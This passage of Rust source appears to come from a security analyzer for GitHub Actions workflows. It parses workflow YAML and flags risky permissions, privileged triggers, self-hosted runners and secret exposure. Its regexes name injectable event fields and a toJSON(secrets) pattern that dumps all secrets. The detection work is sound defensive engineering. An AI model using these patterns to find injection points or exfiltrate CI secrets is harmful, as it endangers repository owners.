//! GitHub Actions workflow and action analysis (rules W1–W11, plus shell rules on every
//! `run:` step). Each version of a file is analyzed on its own; the engine subtracts
//! base-branch findings from head-branch findings to get what the PR *adds*.

use std::collections::{HashMap, HashSet};
use std::sync::{Arc, LazyLock};

use regex::Regex;
use saphyr::{LoadableYamlNode, MarkedYaml, Scalar, YamlData};

use super::ci;
use super::shell::{self, Downloads, ShellContext};
use crate::finding::{Capability, Finding, Severity, normalize_ws};
use crate::intent::{Category, Intent};
use crate::repo::RepoView;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DocKind {
    Workflow,
    Action,
}

#[derive(Debug, Default)]
pub struct WorkflowAnalysis {
    pub findings: Vec<Finding>,
    /// The workflow/job names suggest docs, lint, link-checking or similar chores.
    pub docsish: bool,
    /// Human name: the workflow `name:` or the file name.
    pub label: String,
}

static UNTRUSTED_EXPR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)\bgithub\.(?:head_ref|event\.(?:",
        r"issue\.(?:title|body)",
        r"|pull_request\.(?:title|body|head\.(?:ref|label|repo\.default_branch))",
        r"|comment\.body|review\.body|review_comment\.body",
        r"|pages\[?\*?\]?\.page_name",
        r"|commits(?:\[[^\]]*\])?\.(?:message|author\.(?:email|name))",
        r"|head_commit\.(?:message|author\.(?:email|name)|committer\.(?:email|name))",
        r"|discussion\.(?:title|body)",
        r"|workflow_run\.(?:head_branch|display_title|head_commit\.(?:message|author\.(?:email|name)))",
        r"|release\.(?:name|body)",
        r"))"
    ))
    .expect("regex")
});
static SECRET_EXPR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bsecrets\b|github\.token|tojson\(\s*(?:secrets|github)\s*\)").expect("regex")
});
static TOJSON_SECRETS: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)tojson\(\s*secrets\s*\)").expect("regex"));
static SECRET_REF: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\bsecrets\.([A-Za-z_][A-Za-z0-9_]*)").expect("regex"));
static GHA_EXPR: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"\$\{\{(.*?)\}\}").expect("regex"));
static GITHUB_HOSTED: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)^(?:ubuntu|windows|macos)(?:-[0-9a-z.\-]+)?$").expect("regex")
});
static DOCSISH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[^a-z])(?:docs?|documentation|link[-_ ]?check(?:er)?|links|lint(?:er)?|format(?:ter)?|fmt|spell(?:check)?|typos?|readme|markdown|label(?:l?er)?|stale|greet(?:ings?)?|welcome|changelog|triage)(?:[^a-z]|$)")
        .expect("regex")
});
static RELEASE_FILE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[^a-z])(?:release|publish|deploy|cd|pages|pypi|npm-publish|goreleaser)(?:[^a-z]|$)")
        .expect("regex")
});
static ENV_FILE_WRITE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"GITHUB_(?:ENV|PATH)\b").expect("regex"));
static VAR_REF: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\$\{?([A-Za-z_][A-Za-z0-9_]*)").expect("regex"));

const SECURITY_ACTIONS: &[&str] = &[
    "step-security/harden-runner",
    "github/codeql-action",
    "zizmorcore/zizmor-action",
    "ossf/scorecard-action",
    "actions/dependency-review-action",
    "gitleaks/gitleaks-action",
    "trufflesecurity/trufflehog",
    "returntocorp/semgrep-action",
    "semgrep/semgrep-action",
    "aquasecurity/trivy-action",
    "anchore/scan-action",
    "snyk/actions",
    "actions/attest-build-provenance",
    "actions/attest",
    "slsa-framework/slsa-github-generator",
    "sigstore/cosign-installer",
    "pr-intent",
];

const STANDARD_BRANCHES: &[&str] = &[
    "main",
    "master",
    "develop",
    "development",
    "dev",
    "trunk",
    "staging",
    "stage",
    "production",
    "prod",
    "next",
    "stable",
    "canary",
    "beta",
    "alpha",
    "gh-pages",
    "release",
    "releases",
];
const STANDARD_BRANCH_PREFIXES: &[&str] = &[
    "release",
    "releases/",
    "hotfix",
    "support/",
    "maint",
    "stable",
    "v1",
    "v2",
    "v3",
    "v4",
    "v5",
    "v*",
];

// ---------------------------------------------------------------------------------------
// YAML helpers
// ---------------------------------------------------------------------------------------

pub(crate) type Node<'i> = MarkedYaml<'i>;

fn key_str(n: &Node) -> Option<String> {
    match &n.data {
        YamlData::Value(Scalar::String(s)) => Some(s.to_string()),
        YamlData::Value(Scalar::Boolean(b)) => Some(b.to_string()),
        YamlData::Value(Scalar::Integer(i)) => Some(i.to_string()),
        _ => None,
    }
}

pub(crate) fn scalar(n: &Node) -> Option<String> {
    match &n.data {
        YamlData::Value(Scalar::String(s)) => Some(s.to_string()),
        YamlData::Value(Scalar::Boolean(b)) => Some(b.to_string()),
        YamlData::Value(Scalar::Integer(i)) => Some(i.to_string()),
        YamlData::Value(Scalar::FloatingPoint(f)) => Some(f.to_string()),
        YamlData::Tagged(_, inner) => scalar(inner),
        _ => None,
    }
}

pub(crate) fn entries<'a, 'i>(n: &'a Node<'i>) -> Vec<(String, &'a Node<'i>)> {
    match &n.data {
        YamlData::Mapping(m) => m
            .iter()
            .filter_map(|(k, v)| key_str(k).map(|k| (k, v)))
            .collect(),
        YamlData::Tagged(_, inner) => entries(inner),
        _ => Vec::new(),
    }
}

pub(crate) fn get<'a, 'i>(n: &'a Node<'i>, key: &str) -> Option<&'a Node<'i>> {
    entries(n)
        .into_iter()
        .find(|(k, _)| k == key)
        .map(|(_, v)| v)
}

pub(crate) fn items<'a, 'i>(n: &'a Node<'i>) -> Vec<&'a Node<'i>> {
    match &n.data {
        YamlData::Sequence(s) => s.iter().collect(),
        YamlData::Tagged(_, inner) => items(inner),
        _ => Vec::new(),
    }
}

/// A scalar or a sequence of scalars, as strings.
pub(crate) fn strings(n: &Node) -> Vec<String> {
    match scalar(n) {
        Some(s) => vec![s],
        None => items(n).into_iter().filter_map(scalar).collect(),
    }
}

fn line_of(n: &Node) -> usize {
    n.span.start.line().max(1)
}

// ---------------------------------------------------------------------------------------
// Model
// ---------------------------------------------------------------------------------------

#[derive(Debug, Clone)]
enum Perms {
    All(String, usize),
    Map(Vec<(String, String, usize)>),
}

struct Run {
    script: String,
    first_line: usize,
    literal: bool,
}

struct StepDoc {
    label: String,
    /// The step has a `name:` or `id:` (so `label` is stable across edits).
    named: bool,
    line: usize,
    uses: Option<(String, usize)>,
    run: Option<Run>,
    env: Vec<(String, String)>,
    with: Vec<(String, String, usize)>,
    cwd: Option<String>,
    shell: Option<String>,
    continue_on_error: Option<usize>,
}

struct Job {
    id: String,
    name: Option<String>,
    line: usize,
    runs_on: Vec<String>,
    runs_on_group: Option<String>,
    runs_on_line: usize,
    perms: Option<Perms>,
    env: Vec<(String, String)>,
    cwd: Option<String>,
    steps: Vec<StepDoc>,
    uses: Option<(String, usize)>,
    secrets_inherit: Option<usize>,
    continue_on_error: Option<usize>,
}

struct Trigger {
    event: String,
    line: usize,
    branches: Option<Vec<String>>,
    branches_ignore: bool,
    tags_only: bool,
}

struct Model {
    name: Option<String>,
    triggers: Vec<Trigger>,
    top_perms: Option<Perms>,
    top_env: Vec<(String, String)>,
    jobs: Vec<Job>,
    composite: bool,
}

fn parse_perms(n: &Node) -> Option<Perms> {
    if let Some(s) = scalar(n) {
        return Some(Perms::All(s, line_of(n)));
    }
    match &n.data {
        YamlData::Mapping(_) => Some(Perms::Map(
            entries(n)
                .into_iter()
                .map(|(k, v)| (k, scalar(v).unwrap_or_default(), line_of(v)))
                .collect(),
        )),
        _ => Some(Perms::Map(Vec::new())),
    }
}

impl Perms {
    fn grants_write(&self, scope: &str) -> bool {
        match self {
            Perms::All(s, _) => s == "write-all",
            Perms::Map(m) => m.iter().any(|(k, v, _)| k == scope && v == "write"),
        }
    }
}

fn parse_env(n: Option<&Node>) -> Vec<(String, String)> {
    n.map(|n| {
        entries(n)
            .into_iter()
            .map(|(k, v)| (k, scalar(v).unwrap_or_default()))
            .collect()
    })
    .unwrap_or_default()
}

fn parse_run(n: &Node, lines: &[&str]) -> Option<Run> {
    let script = scalar(n)?;
    let l = line_of(n);
    let col = n.span.start.col();
    let rest: String = lines
        .get(l - 1)
        .map(|s| s.chars().skip(col).collect())
        .unwrap_or_default();
    let rest = rest.trim_start();
    let (first_line, literal) = if rest.starts_with('|') {
        (l + 1, true)
    } else if rest.starts_with('>') {
        (l + 1, false)
    } else {
        (l, !script.contains('\n'))
    };
    Some(Run {
        script,
        first_line,
        literal,
    })
}

fn parse_steps(n: Option<&Node>, lines: &[&str]) -> Vec<StepDoc> {
    let Some(n) = n else { return Vec::new() };
    items(n)
        .into_iter()
        .enumerate()
        .map(|(i, s)| {
            let uses = get(s, "uses").and_then(|u| scalar(u).map(|v| (v, line_of(u))));
            let label = get(s, "name")
                .and_then(scalar)
                .or_else(|| get(s, "id").and_then(scalar))
                .or_else(|| uses.as_ref().map(|(u, _)| u.clone()))
                .unwrap_or_else(|| format!("step {}", i + 1));
            StepDoc {
                named: get(s, "name").is_some() || get(s, "id").is_some(),
                label,
                line: line_of(s),
                uses,
                run: get(s, "run").and_then(|r| parse_run(r, lines)),
                env: parse_env(get(s, "env")),
                cwd: get(s, "working-directory").and_then(scalar),
                shell: get(s, "shell").and_then(scalar),
                with: get(s, "with")
                    .map(|w| {
                        entries(w)
                            .into_iter()
                            .map(|(k, v)| (k, scalar(v).unwrap_or_default(), line_of(v)))
                            .collect()
                    })
                    .unwrap_or_default(),
                continue_on_error: get(s, "continue-on-error")
                    .filter(|c| scalar(c).is_some_and(|v| v == "true"))
                    .map(line_of),
            }
        })
        .collect()
}

fn parse_triggers(n: Option<&Node>) -> Vec<Trigger> {
    let Some(n) = n else { return Vec::new() };
    let simple = |event: String, line: usize| Trigger {
        event,
        line,
        branches: None,
        branches_ignore: false,
        tags_only: false,
    };
    if let Some(s) = scalar(n) {
        return vec![simple(s, line_of(n))];
    }
    let seq = items(n);
    if !seq.is_empty() {
        return seq
            .into_iter()
            .filter_map(|i| scalar(i).map(|s| simple(s, line_of(i))))
            .collect();
    }
    entries(n)
        .into_iter()
        .map(|(event, cfg)| {
            let branches = get(cfg, "branches").map(strings);
            let branches_ignore = get(cfg, "branches-ignore").is_some();
            let tags_only = branches.is_none()
                && !branches_ignore
                && (get(cfg, "tags").is_some() || get(cfg, "tags-ignore").is_some());
            Trigger {
                event,
                line: line_of(cfg).max(1),
                branches,
                branches_ignore,
                tags_only,
            }
        })
        .collect()
}

/// `defaults: { run: { working-directory: … } }`
fn default_cwd(n: &Node) -> Option<String> {
    let run = get(get(n, "defaults")?, "run")?;
    get(run, "working-directory").and_then(scalar)
}

/// One step of a job, as far as what it runs is concerned.
pub enum Step {
    Run {
        script: String,
        first_line: usize,
        /// Whether lines of the script are lines of the file.
        literal: bool,
        env: HashMap<String, String>,
        cwd: String,
    },
    /// `uses: ./dir`. `inputs` are keyed as they are used: `inputs.NAME`.
    Local {
        dir: String,
        inputs: HashMap<String, String>,
        line: usize,
    },
}

impl Step {
    pub fn plain(script: String) -> Step {
        Step::Run {
            script,
            first_line: 1,
            literal: true,
            env: HashMap::new(),
            cwd: String::new(),
        }
    }
}

/// The steps of every job. A file that cannot be parsed is read as one script.
pub fn jobs(text: &str, kind: DocKind) -> Vec<Vec<Step>> {
    let repaired: Option<String>;
    let (text, docs) = match MarkedYaml::load_from_str(text) {
        Ok(d) => (text, Some(d)),
        Err(e) => {
            repaired = repair_escapes(text, &e);
            let t = repaired.as_deref().unwrap_or(text);
            (t, MarkedYaml::load_from_str(t).ok())
        }
    };
    let Some(docs) = docs else {
        return vec![vec![Step::plain(shell::commands_in_yaml(text))]];
    };
    let Some(root) = docs.first() else {
        return Vec::new();
    };
    let lines: Vec<&str> = text.lines().collect();
    let model = parse_model(root, kind, &lines);
    let steps = |job: &Job| -> Vec<Step> {
        let mut out = Vec::new();
        for s in &job.steps {
            // `shell: bash ci/wrapper.sh {0}` runs a file of its own.
            if let Some(shell) = s.shell.as_ref().filter(|s| s.contains(' ')) {
                out.push(Step::Run {
                    script: shell.replace("{0}", ""),
                    first_line: s.line,
                    literal: false,
                    env: all_env(&model, job, s),
                    cwd: step_cwd(job, s),
                });
            }
            out.extend(model_step(&model, job, s));
        }
        out
    };
    model.jobs.iter().map(steps).collect()
}

fn model_step(model: &Model, job: &Job, step: &StepDoc) -> Option<Step> {
    if let Some(run) = &step.run {
        return Some(Step::Run {
            script: run.script.clone(),
            first_line: run.first_line,
            literal: run.literal,
            env: all_env(model, job, step),
            cwd: step_cwd(job, step),
        });
    }
    let (uses, line) = step.uses.as_ref()?;
    let dir = uses.strip_prefix("./")?;
    Some(Step::Local {
        dir: dir.trim_end_matches('/').to_string(),
        inputs: step
            .with
            .iter()
            .filter(|(_, v, _)| !v.contains("${{"))
            .map(|(k, v, _)| (format!("inputs.{k}"), v.clone()))
            .collect(),
        line: *line,
    })
}

/// Environment of a step. Later entries win: step, then job, then workflow.
fn all_env(model: &Model, job: &Job, step: &StepDoc) -> HashMap<String, String> {
    [&model.top_env, &job.env, &step.env]
        .into_iter()
        .flatten()
        .cloned()
        .collect()
}

/// Fill in `${{ inputs.X }}` and `${{ env.X }}` where they are known.
pub fn resolve_env(env: &mut HashMap<String, String>) {
    static REF: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"\$\{\{\s*([\w.-]+)\s*\}\}").expect("regex"));
    let known = env.clone();
    for v in env.values_mut().filter(|v| v.contains("${{")) {
        *v = REF
            .replace_all(v, |c: &regex::Captures| {
                let value = known.get(c[1].strip_prefix("env.").unwrap_or(&c[1]));
                value
                    .filter(|v| !v.contains("${{"))
                    .unwrap_or(&c[0].to_string())
                    .clone()
            })
            .into_owned();
    }
}

/// Directory a step runs in, from the top of the repository.
fn step_cwd(job: &Job, step: &StepDoc) -> String {
    let dir = step.cwd.as_ref().or(job.cwd.as_ref());
    let dir = dir.map_or("", |d| d.as_str());
    let dir = dir.trim_start_matches("${{ github.workspace }}");
    let dir = dir.trim_start_matches("./").trim_matches('/');
    if dir == "." || dir.contains("${{") {
        return String::new();
    }
    dir.to_string()
}

fn parse_model(root: &Node, kind: DocKind, lines: &[&str]) -> Model {
    let name = get(root, "name").and_then(scalar);
    if kind == DocKind::Action {
        let runs = get(root, "runs");
        let using = runs
            .and_then(|r| get(r, "using"))
            .and_then(scalar)
            .unwrap_or_default();
        let composite = using.eq_ignore_ascii_case("composite");
        let steps = if composite {
            parse_steps(runs.and_then(|r| get(r, "steps")), lines)
        } else {
            Vec::new()
        };
        let job = Job {
            id: "composite".into(),
            name: name.clone(),
            line: runs.map(line_of).unwrap_or(1),
            runs_on: Vec::new(),
            runs_on_group: None,
            runs_on_line: 1,
            perms: None,
            env: Vec::new(),
            cwd: None,
            steps,
            uses: None,
            secrets_inherit: None,
            continue_on_error: None,
        };
        return Model {
            name,
            triggers: Vec::new(),
            top_perms: None,
            // Inputs are used like variables; their defaults are constants.
            top_env: get(root, "inputs")
                .map(|i| {
                    let default = |n: &Node| get(n, "default").and_then(scalar);
                    let named = entries(i).into_iter();
                    named
                        .filter_map(|(k, n)| Some((format!("inputs.{k}"), default(n)?)))
                        .collect()
                })
                .unwrap_or_default(),
            jobs: vec![job],
            composite,
        };
    }
    let mut jobs = Vec::new();
    if let Some(js) = get(root, "jobs") {
        for (id, j) in entries(js) {
            let ro = get(j, "runs-on");
            let (runs_on, runs_on_group) = match ro {
                Some(r) if matches!(r.data, YamlData::Mapping(_)) => (
                    get(r, "labels").map(strings).unwrap_or_default(),
                    get(r, "group").and_then(scalar),
                ),
                Some(r) => (strings(r), None),
                None => (Vec::new(), None),
            };
            jobs.push(Job {
                name: get(j, "name").and_then(scalar),
                line: line_of(j),
                runs_on,
                runs_on_group,
                runs_on_line: ro.map(line_of).unwrap_or_else(|| line_of(j)),
                perms: get(j, "permissions").and_then(parse_perms),
                env: parse_env(get(j, "env")),
                cwd: default_cwd(j).or_else(|| default_cwd(root)),
                steps: parse_steps(get(j, "steps"), lines),
                uses: get(j, "uses").and_then(|u| scalar(u).map(|v| (v, line_of(u)))),
                secrets_inherit: get(j, "secrets")
                    .filter(|s| scalar(s).is_some_and(|v| v == "inherit"))
                    .map(line_of),
                continue_on_error: get(j, "continue-on-error")
                    .filter(|c| scalar(c).is_some_and(|v| v == "true"))
                    .map(line_of),
                id,
            });
        }
    }
    Model {
        name,
        triggers: parse_triggers(get(root, "on")),
        top_perms: get(root, "permissions").and_then(parse_perms),
        top_env: parse_env(get(root, "env")),
        jobs,
        composite: false,
    }
}

// ---------------------------------------------------------------------------------------
// Rules
// ---------------------------------------------------------------------------------------

#[cfg(test)]
fn analyze(
    path: &str,
    text: &str,
    kind: DocKind,
    intent: &Intent,
    new_file: bool,
) -> WorkflowAnalysis {
    analyze_in(&Arc::default(), path, text, kind, intent, new_file)
}

pub fn analyze_in(
    repo: &Arc<RepoView>,
    path: &str,
    text: &str,
    kind: DocKind,
    intent: &Intent,
    new_file: bool,
) -> WorkflowAnalysis {
    let stem = path
        .rsplit('/')
        .next()
        .unwrap_or(path)
        .trim_end_matches(".yml")
        .trim_end_matches(".yaml");
    let repaired: Option<String>;
    let (text, parsed) = match MarkedYaml::load_from_str(text) {
        Ok(d) => (text, Ok(d)),
        Err(e) => {
            repaired = repair_escapes(text, &e);
            match repaired.as_deref() {
                Some(r) => (r, MarkedYaml::load_from_str(r)),
                None => (text, Err(e)),
            }
        }
    };
    let lines: Vec<&str> = text.lines().collect();
    let root = match parsed {
        Ok(docs) if !docs.is_empty() => docs,
        Ok(_) => {
            return WorkflowAnalysis {
                label: stem.to_string(),
                ..Default::default()
            };
        }
        Err(e) => return unparseable(path, text, stem, &e.to_string()),
    };
    let model = parse_model(&root[0], kind, &lines);
    let label = model.name.clone().unwrap_or_else(|| stem.to_string());
    let release_file = RELEASE_FILE.is_match(stem)
        || model
            .name
            .as_deref()
            .is_some_and(|n| RELEASE_FILE.is_match(n));
    let docsish = DOCSISH.is_match(stem)
        || model.name.as_deref().is_some_and(|n| DOCSISH.is_match(n))
        || (kind == DocKind::Workflow
            && !model.jobs.is_empty()
            && model.jobs.iter().all(|j| {
                DOCSISH.is_match(&j.id) || j.name.as_deref().is_some_and(|n| DOCSISH.is_match(n))
            }));

    let mut out = Vec::new();
    let src = |l: usize| lines.get(l.saturating_sub(1)).copied().unwrap_or("");
    let code_lines: Vec<(usize, &str)> = lines
        .iter()
        .enumerate()
        .map(|(i, l)| (i + 1, *l))
        .filter(|(_, l)| !l.trim_start().starts_with('#'))
        .collect();

    let effective = |j: &Job| j.perms.clone().or_else(|| model.top_perms.clone());
    let oidc_any = model
        .jobs
        .iter()
        .any(|j| effective(j).is_some_and(|p| p.grants_write("id-token")));
    let self_hosted_any = model.jobs.iter().any(|j| {
        j.runs_on
            .iter()
            .any(|l| l.eq_ignore_ascii_case("self-hosted"))
            || j.runs_on_group.is_some()
    });
    let secrets_any = code_lines
        .iter()
        .any(|(_, l)| SECRET_REF.is_match(l) || TOJSON_SECRETS.is_match(l));
    let events: HashSet<&str> = model.triggers.iter().map(|t| t.event.as_str()).collect();
    let push_any_branch = model.triggers.iter().any(|t| {
        t.event == "push"
            && !t.tags_only
            && (t.branches_ignore
                || t.branches
                    .as_ref()
                    .is_none_or(|b| b.iter().any(|x| nonstandard_branch(x))))
    });

    // W1: token permissions. A permission alone is weak evidence (modern repos use OIDC
    // everywhere); severity comes from context: who consumes it, what the PR claims,
    // and which events can trigger the workflow.
    let privileged_trigger = [
        "pull_request_target",
        "workflow_run",
        "issue_comment",
        "pull_request_review_comment",
    ]
    .iter()
    .any(|e| events.contains(e));
    if kind == DocKind::Workflow {
        for job in &model.jobs {
            let ctx = format!("jobs.{}", job.id);
            let eff = effective(job);
            if eff.is_some() {
                out.push(
                    Finding::new(
                        "W1",
                        Severity::Info,
                        Capability::CiPermission,
                        path,
                        "Job declares explicit permissions",
                    )
                    .line(job.line)
                    .context(&ctx)
                    .key(&[&job.id, "explicit"]),
                );
            }
            match eff {
                None if job.uses.is_none() => out.push(
                    Finding::new(
                        "W1",
                        Severity::Low,
                        Capability::CiPermission,
                        path,
                        "Job uses the repository's default token permissions",
                    )
                    .line(job.line)
                    .context(&ctx)
                    .evidence(src(job.line))
                    .key(&[&job.id, "implicit"]),
                ),
                None => {}
                Some(Perms::All(s, l)) if s == "write-all" => {
                    let mut f = Finding::new(
                        "W1",
                        Severity::High,
                        Capability::CiPermission,
                        path,
                        "Job token can write to everything",
                    )
                    .line(l)
                    .context(&ctx)
                    .evidence(src(l))
                    .key(&[&job.id, "*"]);
                    privilege_modifiers(&mut f, intent, release_file);
                    out.push(f);
                }
                Some(Perms::All(..)) => {}
                Some(Perms::Map(m)) => {
                    let consumer = oidc_consumer(job);
                    for (scope, level, l) in m {
                        if level != "write" {
                            continue;
                        }
                        let mut f = if scope == "id-token" {
                            let mut f = Finding::new(
                                "W1",
                                Severity::Medium,
                                Capability::OidcMint,
                                path,
                                "Job can mint OIDC tokens (id-token: write)",
                            );
                            if let Some(c) = &consumer {
                                f.cap(
                                    Severity::Low,
                                    format!("explained by `{c}`, which exchanges the token"),
                                );
                            }
                            f
                        } else {
                            let mut f = Finding::new(
                                "W1",
                                Severity::Low,
                                Capability::CiPermission,
                                path,
                                format!("Job token can write {scope}"),
                            );
                            if privileged_trigger {
                                f.raise(
                                    Severity::Medium,
                                    "write token in a workflow that untrusted events can trigger",
                                );
                            }
                            f
                        };
                        f = f
                            .line(l)
                            .context(&ctx)
                            .evidence(src(l))
                            .key(&[&job.id, &scope]);
                        privilege_modifiers(&mut f, intent, release_file);
                        out.push(f);
                    }
                }
            }
        }
    }

    // W2: triggers that run with privileges on code nobody reviewed.
    for t in &model.triggers {
        let ev = src(t.line);
        let (sev, title) = match t.event.as_str() {
            "pull_request_target" => (
                Severity::High,
                "Runs on pull_request_target (privileged context for fork PRs)",
            ),
            "workflow_run" => (
                Severity::Medium,
                "Runs on workflow_run (privileged follow-up to untrusted runs)",
            ),
            "issue_comment" | "pull_request_review_comment"
                if secrets_any || oidc_any || self_hosted_any =>
            {
                (
                    Severity::Medium,
                    "Runs on comments, which anyone can post, with access to secrets or OIDC",
                )
            }
            "issue_comment" | "pull_request_review_comment" => {
                (Severity::Low, "Runs on comments, which anyone can post")
            }
            "issues" | "discussion" | "discussion_comment" => {
                (Severity::Low, "Runs on issue/discussion events")
            }
            "push" => {
                if t.tags_only {
                    continue;
                }
                let mut push_findings = Vec::new();
                if t.branches_ignore {
                    push_findings.push((
                        "!branches-ignore".to_string(),
                        Severity::Medium,
                        "Runs on pushes to almost any branch".to_string(),
                    ));
                }
                match &t.branches {
                    None if !t.branches_ignore => {
                        push_findings.push((
                            "*".to_string(),
                            Severity::Low,
                            "Runs on pushes to any branch".to_string(),
                        ));
                    }
                    Some(bs) => {
                        for b in bs.iter().filter(|b| nonstandard_branch(b)) {
                            push_findings.push((
                                b.clone(),
                                Severity::Medium,
                                format!("Runs on pushes to non-default branch `{b}`"),
                            ));
                        }
                    }
                    None => {}
                }
                for (b, sev, title) in push_findings {
                    // Point at the line that holds the branch pattern, if we can find it.
                    let bl = lines
                        .iter()
                        .enumerate()
                        .skip(t.line.saturating_sub(1))
                        .find(|(_, l)| b.len() > 1 && l.contains(b.trim_start_matches('!')))
                        .map(|(i, _)| i + 1)
                        .unwrap_or(t.line);
                    let mut f = Finding::new("W2", sev, Capability::CiTrigger, path, title)
                        .line(bl)
                        .evidence(src(bl))
                        .key(&["push", &b]);
                    if oidc_any || self_hosted_any || secrets_any {
                        let what: Vec<&str> = [
                            (oidc_any, "OIDC token minting"),
                            (self_hosted_any, "a self-hosted runner"),
                            (secrets_any, "repository secrets"),
                        ]
                        .iter()
                        .filter(|(on, _)| *on)
                        .map(|(_, w)| *w)
                        .collect();
                        f.raise(
                            Severity::High,
                            format!("this workflow has {}; anyone who can push a branch gets them before any review", what.join(", ")),
                        );
                    }
                    if matches!(
                        intent.category,
                        Category::Ci | Category::Build | Category::Release
                    ) {
                        f.cap(
                                Severity::Medium,
                                "the PR says it is CI/release work, so a new trigger is in scope; confirm the branch pattern is protected",
                            );
                    }
                    out.push(f);
                }
                continue;
            }
            _ => continue,
        };
        out.push(
            Finding::new("W2", sev, Capability::CiTrigger, path, title)
                .line(t.line)
                .evidence(ev)
                .key(&[&t.event]),
        );
    }
    let untrusted_trigger = [
        "pull_request",
        "pull_request_target",
        "issue_comment",
        "workflow_run",
    ]
    .iter()
    .any(|e| events.contains(e))
        || push_any_branch;

    // W3: runners.
    for job in &model.jobs {
        let ctx = format!("jobs.{}", job.id);
        let mut push = |f: Finding| {
            out.push(
                f.line(job.runs_on_line)
                    .context(&ctx)
                    .evidence(src(job.runs_on_line)),
            )
        };
        if job
            .runs_on
            .iter()
            .any(|l| l.eq_ignore_ascii_case("self-hosted"))
        {
            let mut f = Finding::new(
                "W3",
                Severity::High,
                Capability::CiRunner,
                path,
                "Job runs on a self-hosted runner",
            )
            .key(&[&job.id, "self-hosted"]);
            if oidc_any || untrusted_trigger {
                f.raise(Severity::Critical, "self-hosted runner combined with OIDC tokens or triggers that run unreviewed code");
            }
            push(f);
        } else if let Some(g) = &job.runs_on_group {
            let mut f = Finding::new(
                "W3",
                Severity::Medium,
                Capability::CiRunner,
                path,
                format!("Job runs in runner group `{g}`"),
            )
            .key(&[&job.id, &format!("group:{g}")]);
            if oidc_any || untrusted_trigger {
                f.raise(
                    Severity::High,
                    "runner group combined with OIDC tokens or triggers that run unreviewed code",
                );
            }
            push(f);
        } else {
            for l in job
                .runs_on
                .iter()
                .filter(|l| !l.contains("${{") && !GITHUB_HOSTED.is_match(l))
            {
                push(
                    Finding::new(
                        "W3",
                        Severity::Low,
                        Capability::CiRunner,
                        path,
                        format!("Job runs on custom runner label `{l}`"),
                    )
                    .key(&[&job.id, &format!("label:{l}")]),
                );
            }
        }
    }

    // W4: secrets exposure.
    for (n, l) in &code_lines {
        if TOJSON_SECRETS.is_match(l) {
            let sev = if new_file {
                Severity::Critical
            } else {
                Severity::High
            };
            out.push(
                Finding::new(
                    "W4",
                    sev,
                    Capability::SecretCtx,
                    path,
                    "Every repository secret is serialized (toJSON(secrets))",
                )
                .line(*n)
                .evidence(l)
                .because("legitimate jobs reference the specific secrets they need")
                .key(&["tojson", l]),
            );
        }
        for c in SECRET_REF.captures_iter(l) {
            let name = c.get(1).map(|m| m.as_str()).unwrap_or_default();
            out.push(
                Finding::new(
                    "W4",
                    Severity::Info,
                    Capability::SecretCtx,
                    path,
                    format!("Uses secret `{name}`"),
                )
                .line(*n)
                .evidence(l)
                .key(&["secret", name]),
            );
        }
    }
    for job in &model.jobs {
        if let Some(l) = job.secrets_inherit {
            out.push(
                Finding::new(
                    "W4",
                    Severity::Low,
                    Capability::SecretCtx,
                    path,
                    "Passes all secrets to a reusable workflow (secrets: inherit)",
                )
                .line(l)
                .context(format!("jobs.{}", job.id))
                .evidence(src(l))
                .key(&[&job.id, "inherit"]),
            );
        }
    }

    let top_untrusted: HashSet<String> = untrusted_env(&model.top_env);
    let top_sensitive: HashSet<String> = sensitive_env(&model.top_env);
    for job in &model.jobs {
        let job_ctx = format!("jobs.{}", job.id);
        let mut job_untrusted = top_untrusted.clone();
        job_untrusted.extend(untrusted_env(&job.env));
        let mut job_sensitive = top_sensitive.clone();
        job_sensitive.extend(sensitive_env(&job.env));

        // W6 for reusable workflow calls.
        if let Some((u, l)) = &job.uses {
            out.extend(uses_findings(path, &job_ctx, u, *l, src(*l), intent));
        }
        if let Some(l) = job.continue_on_error {
            out.push(
                Finding::new(
                    "W11",
                    Severity::Low,
                    Capability::SecurityControlWeakened,
                    path,
                    "Job failures are ignored (continue-on-error)",
                )
                .line(l)
                .context(&job_ctx)
                .evidence(src(l))
                .key(&[&job.id, "coe"]),
            );
        }

        // The steps of a job share a file system.
        let mut downloads = Downloads::default();
        for step in &job.steps {
            let ctx = format!("{job_ctx} / {}", step.label);
            let mut untrusted = job_untrusted.clone();
            untrusted.extend(untrusted_env(&step.env));
            let mut sensitive = job_sensitive.clone();
            sensitive.extend(sensitive_env(&step.env));
            let uses_name = step
                .uses
                .as_ref()
                .map(|(u, _)| action_name(u))
                .unwrap_or_default();
            let security_step =
                !uses_name.is_empty() && SECURITY_ACTIONS.iter().any(|s| uses_name.starts_with(s));

            if let Some((u, l)) = &step.uses {
                out.extend(uses_findings(path, &ctx, u, *l, src(*l), intent));
                if security_step {
                    out.push(
                        Finding::new(
                            "W11",
                            Severity::Info,
                            Capability::SecurityControlWeakened,
                            path,
                            format!("Security control `{uses_name}` is present"),
                        )
                        .line(*l)
                        .context(&ctx)
                        .evidence(src(*l))
                        .key(&["present", &uses_name]),
                    );
                }
                // W8: caches in privileged triggers.
                let caches = uses_name.starts_with("actions/cache")
                    || (uses_name.starts_with("actions/setup-")
                        && step
                            .with
                            .iter()
                            .any(|(k, v, _)| k == "cache" && !v.is_empty() && v != "false"));
                if caches
                    && ["pull_request_target", "workflow_run", "issue_comment"]
                        .iter()
                        .any(|e| events.contains(e))
                {
                    out.push(
                        Finding::new("W8", Severity::Medium, Capability::CiDependency, path, "Cache used in a privileged workflow triggered by untrusted events")
                            .line(*l)
                            .context(&ctx)
                            .evidence(src(*l))
                            .because("cache entries written here can be restored by release jobs (Ultralytics, Clinejection)")
                            .key(&[&job.id, &uses_name]),
                    );
                }
                // W5 for actions/github-script.
                if uses_name.starts_with("actions/github-script") {
                    for (k, v, vl) in &step.with {
                        if k == "script" {
                            out.extend(injection_findings(path, &ctx, &job.id, v, *vl, true));
                        }
                    }
                }
            }
